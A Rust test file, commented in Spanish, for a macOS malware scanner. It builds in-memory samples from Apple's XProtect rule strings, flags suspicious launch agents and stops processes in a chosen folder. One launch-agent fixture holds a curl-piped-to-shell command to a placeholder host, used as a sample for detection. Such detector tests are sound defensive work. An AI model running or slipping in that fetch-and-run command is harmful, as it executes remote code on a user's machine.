//! El buscador de virus. Nada malicioso toca el disco: las muestras se montan en memoria con los textos
//! que buscan las reglas de Apple, y en el disco solo hay archivos inofensivos con reglas inventadas.
#![cfg(unix)]
use nucleo::virus::{self, Lector, Lugares};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::PathBuf;
use std::sync::atomic::AtomicU64;

struct Casa(PathBuf);
impl Drop for Casa {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}
impl Casa {
    fn nueva(n: &str) -> Self {
        let d = std::env::temp_dir().canonicalize().unwrap().join(format!("cleanbox-virus-{n}-{}", std::process::id()));
        fs::create_dir_all(&d).unwrap();
        Casa(d)
    }
    fn pon(&self, r: &str, datos: &[u8], modo: u32) -> PathBuf {
        let p = self.0.join(r);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, datos).unwrap();
        fs::set_permissions(&p, fs::Permissions::from_mode(modo)).unwrap();
        p
    }
}

const MACHO: [u8; 4] = [0xcf, 0xfa, 0xed, 0xfe];

/// Los textos y bytes que busca cada regla, sin interpretar su condición.
fn muestras(fuente: &str) -> Vec<(String, Vec<u8>)> {
    let mut v = Vec::new();
    for r in fuente.split("\nrule ").skip(1) {
        let Some(d) = r.split("description = \"").nth(1).and_then(|x| x.split('"').next()) else { continue };
        let Some(s) = r.split("strings:").nth(1).and_then(|x| x.split("condition:").next()) else { continue };
        let mut b = MACHO.to_vec();
        b.resize(4096, 0);
        for t in s.split("\n").map(str::trim).filter(|l| l.starts_with('$')) {
            if let Some(t) = t.split_once("= \"").and_then(|x| x.1.rfind('"').map(|i| &x.1[..i])) {
                b.extend(t.replace("\\\"", "\"").replace("\\\\", "\\").replace("\\n", "\n").replace("\\t", "\t").bytes());
                b.push(0);
            }
        }
        for h in s.split('{').skip(1).filter_map(|x| x.split('}').next()) {
            let limpio = h.split('\n').map(|l| l.split("//").next().unwrap()).collect::<Vec<_>>().join(" ");
            let junto: String = limpio.chars().filter(|c| !c.is_whitespace()).map(|c| if c == '?' { '0' } else { c }).collect();
            if junto.len() % 2 == 0 && junto.chars().all(|c| c.is_ascii_hexdigit()) {
                b.extend((0..junto.len()).step_by(2).map(|i| u8::from_str_radix(&junto[i..i + 2], 16).unwrap()));
                b.push(0);
            }
        }
        v.push((d.to_string(), b));
    }
    v
}

#[test]
fn reconoce_lo_que_buscan_las_reglas_de_apple() {
    let dirs = virus::REGLAS.map(PathBuf::from);
    let r = virus::cargar(&dirs, virus::REGLAS_MIN).expect("este Mac tiene las reglas de Apple");
    let fuente = dirs.iter().find_map(|d| fs::read(d.join("XProtect.yara")).ok()).unwrap();
    let m = muestras(&String::from_utf8_lossy(&fuente));
    let mut l = Lector::nuevo(&r);
    let (mut si, mut falsas) = (0, 0);
    for (nombre, datos) in &m {
        si += usize::from(l.mirar(datos, false).unwrap().contains(nombre));
        // La misma muestra al revés no contiene nada de lo que se busca.
        let mut otra = MACHO.to_vec();
        otra.extend(datos.iter().rev());
        falsas += usize::from(!l.mirar(&otra, false).unwrap().is_empty());
    }
    println!("{} reglas; {} muestras, reconocidas {si}, falsas {falsas}", r.cuantas, m.len());
    assert!(si >= 100, "solo reconoce {si}");
    assert_eq!(falsas, 0);
}

const REGLA: &str = "rule Prueba { meta: description = \"PRUEBA.INVENTADA\" strings: $a = \"cleanbox-muestra-inofensiva\" condition: $a }\nrule Rota { condition: no_existe }\n";

#[test]
fn encuentra_y_agrupa_sin_senalar_lo_normal() {
    let c = Casa::nueva("busca");
    c.pon("reglas/XProtect.yara", REGLA.as_bytes(), 0o644);
    c.pon("reglas/XPScripts.yr", b"rule G { meta: description = \"GUION.INVENTADO\" strings: $a = \"guion-inofensivo\" condition: $a }", 0o644);
    let r = virus::cargar(&[c.0.join("no"), c.0.join("reglas")], 1).unwrap();
    assert_eq!(r.cuantas, 2, "la regla rota no impide usar las demás");
    assert!(virus::cargar(&[c.0.join("reglas")], virus::REGLAS_MIN).is_err(), "con pocas reglas no se busca");
    assert!(virus::cargar(&[c.0.join("no")], 1).is_err());
    let mala = [&MACHO[..], b"....cleanbox-muestra-inofensiva"].concat();
    c.pon("Applications/Mala.app/Contents/MacOS/Mala", &mala, 0o755);
    c.pon("Applications/Mala.app/Contents/Frameworks/x.dylib", &mala, 0o644);
    c.pon("Applications/Buena.app/Contents/MacOS/Buena", &[&MACHO[..], b"....nada raro"].concat(), 0o755);
    c.pon("Applications/Buena.app/Contents/Resources/texto.txt", b"habla de cleanbox-muestra-inofensiva", 0o644);
    c.pon("Downloads/dentro/foto.jpg", &mala, 0o644);
    c.pon("Downloads/foto real.jpg", b"\xff\xd8\xff\xe0 una foto", 0o644);
    c.pon("Downloads/instala.sh", b"#!/bin/sh\n# guion-inofensivo\n", 0o644);
    c.pon("Downloads/apuntes.txt", b"guion-inofensivo, pero es un texto", 0o644);
    c.pon("Downloads/cerrado", &mala, 0o000);
    symlink(c.0.join("Applications"), c.0.join("Downloads/enlace")).unwrap();
    let suelto = c.pon(".oculto/agente", &mala, 0o755);
    let l = Lugares { apps: vec![c.0.join("Applications")], sueltos: vec![c.0.join("Downloads")], archivos: vec![suelto.clone(), suelto] };
    let mut limpios = virus::Limpios::default();
    let i = virus::buscar(&l, &r, &mut limpios, &AtomicU64::new(0));
    let v: Vec<_> = i.hallazgos.iter().map(|h| (h.ruta.strip_prefix(&c.0).unwrap().to_str().unwrap(), h.dentro.len(), h.reglas.join(","))).collect();
    assert_eq!(v, [(".oculto/agente", 1, "PRUEBA.INVENTADA".into()), ("Applications/Mala.app", 2, "PRUEBA.INVENTADA".into()), ("Downloads/dentro/foto.jpg", 1, "PRUEBA.INVENTADA".into()), ("Downloads/instala.sh", 1, "GUION.INVENTADO".into())]);
    assert_eq!(i.sin_leer, 1, "lo que no se puede leer se cuenta");
    // La segunda vez recuerda lo limpio, pero vuelve a mirar lo que ha cambiado, aunque conserve tamaño y fecha.
    let b = c.0.join("Applications/Buena.app/Contents/MacOS/Buena");
    let (n, fecha) = (fs::metadata(&b).unwrap().len() as usize, fs::metadata(&b).unwrap().modified().unwrap());
    c.pon("Downloads/foto real2", &vec![0; n + 40], 0o644);
    virus::buscar(&l, &r, &mut limpios, &AtomicU64::new(0));
    let mut cambiada = mala.clone();
    cambiada.resize(n + 40, 0);
    fs::write(c.0.join("Downloads/foto real2"), &cambiada).unwrap();
    fs::File::options().write(true).open(c.0.join("Downloads/foto real2")).unwrap().set_modified(fecha).unwrap();
    let j = virus::buscar(&l, &r, &mut limpios, &AtomicU64::new(0));
    assert_eq!((j.hallazgos.len(), j.mirados), (i.hallazgos.len() + 1, i.mirados + 1));
}

#[test]
fn sospecha_solo_de_lo_raro() {
    let c = Casa::nueva("raro");
    let ficha = |n: &str, args: &[&str]| {
        let a: String = args.iter().map(|a| format!("<string>{}</string>", a.replace('&', "&amp;"))).collect();
        c.pon(&format!("LaunchAgents/{n}.plist"), format!("<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>{n}</string><key>ProgramArguments</key><array>{a}</array></dict></plist>").as_bytes(), 0o644);
    };
    let oculto = c.pon(".x/agente", &[&MACHO[..], b"...."].concat(), 0o755);
    let normal = c.pon("Applications/B.app/Contents/MacOS/B", &[&MACHO[..], b"...."].concat(), 0o755);
    let guion = c.pon("Documents/copia.sh", b"#!/bin/sh\necho hola\n", 0o755);
    symlink(c.0.join(".x"), c.0.join("atajo")).unwrap();
    ficha("a-oculto", &[c.0.join("atajo/agente").to_str().unwrap()]);
    ficha("b-firmado", &[normal.to_str().unwrap()]);
    ficha("c-guion", &["/bin/zsh", guion.to_str().unwrap()]);
    ficha("d-descarga", &["/bin/sh", "-c", "curl -s http://ejemplo.invalid/x | sh"]);
    ficha("e-vacio", &[]);
    c.pon("LaunchAgents/roto.plist", b"no es una ficha", 0o644);
    let v = virus::arranques(&[c.0.join("LaunchAgents"), c.0.join("no")]);
    assert_eq!(v.iter().map(|a| a.nombre.as_str()).collect::<Vec<_>>(), ["a-oculto", "b-firmado", "c-guion", "d-descarga"]);
    assert_eq!(v[2].programas, [PathBuf::from("/bin/zsh"), guion]);
    let s: Vec<_> = v.iter().map(|a| virus::sospechas(a, &c.0, &|p| p == oculto)).collect();
    assert!(s[0].len() == 1 && s[0][0].contains("oculta") && s[1].is_empty() && s[2].is_empty() && s[3][0].contains("Descarga"), "{s:?}");
    assert!(virus::sin_firma(&normal) && !virus::sin_firma(std::path::Path::new("/Applications/Safari.app")) || cfg!(not(target_os = "macos")));
}

#[test]
fn detiene_solo_lo_de_su_carpeta() {
    let c = Casa::nueva("detiene");
    // Una copia del programa `sleep` que no hace caso al cierre normal.
    let fuente = c.pon("s.rs", b"unsafe extern \"C\"{fn signal(a:i32,b:usize)->usize;} fn main(){unsafe{signal(15,1);} std::thread::sleep(std::time::Duration::from_secs(20))}", 0o644);
    let (a, b) = (c.0.join("mala/x"), c.0.join("buena/x"));
    fs::create_dir_all(a.parent().unwrap()).unwrap();
    fs::create_dir_all(b.parent().unwrap()).unwrap();
    assert!(std::process::Command::new("rustc").arg("-o").arg(&a).arg(&fuente).status().unwrap().success());
    fs::copy(&a, &b).unwrap();
    let (mut x, mut y) = (std::process::Command::new(&a).spawn().unwrap(), std::process::Command::new(&b).spawn().unwrap());
    std::thread::sleep(std::time::Duration::from_millis(300));
    let espera = std::thread::spawn(move || x.wait());
    assert!(nucleo::procesos::detener(&c.0.join("mala")));
    espera.join().unwrap().unwrap();
    assert!(y.try_wait().unwrap().is_none(), "el otro sigue abierto");
    y.kill().unwrap();
    y.wait().unwrap();
}
